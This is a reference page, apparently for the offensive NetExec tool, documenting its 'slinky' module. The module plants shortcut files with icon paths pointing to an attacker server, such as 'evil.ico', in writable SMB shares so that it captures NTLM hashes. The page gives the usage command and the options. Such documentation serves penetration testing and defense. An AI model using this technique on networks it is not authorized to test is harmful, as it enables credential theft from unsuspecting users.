# `slinky`

> Creates windows shortcuts with the icon attribute containing a URI to the specified  server (default SMB) in all shares with write permissions

<p class="nxc-badges"><span class="nxc-badge nb-cred">Any cred</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span></p>

| | |
|---|---|
| **Access tier** | You have a valid credential (domain or local, non-admin) |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb` |
| **Requires** | `share-write` |
| **Produces** | <span class="nxc-badge nb-prod-hot">NTLM capture</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **write access to a share**.

!!! tip "When to use it"

    Lighter-weight sibling of drop-sc/drop-library-ms/scuffy for coercing NTLM auth via share icon rendering. Not in the official wiki — found by reading nxc/modules/slinky.py directly.

!!! danger "Opsec — loud"

    Writes a .lnk file with a malicious icon URI to every writable share; triggers when Explorer renders the icon (just browsing the share is enough), capturing NTLMv2 against SERVER.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `SERVER` | IP of the listening server (running Responder, etc) |
    | `NAME` | LNK file name written to the share(s) |
    | `ICO_URI` | Override full ICO path (e.g. http://192.168.1.2/evil.ico or \\\\192.168.1.2\\testing_path\\icon.ico) |
    | `SHARES` | Specific shares to write to (comma separated, e.g. SHARES=share1,share2,share3) |
    | `IGNORE` | Specific shares to ignore (comma separated, default: C$,ADMIN$,NETLOGON,SYSVOL) |
    | `CLEANUP` | Cleanup (choices: True or False) |

## Usage

```bash
nxc smb <target> -u <user> -p <pass> -M slinky -o SERVER=<value>
```

Options: `SERVER`, `NAME`, `ICO_URI`, `SHARES`, `IGNORE`, `CLEANUP` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/slinky.py` (99 lines)</small>
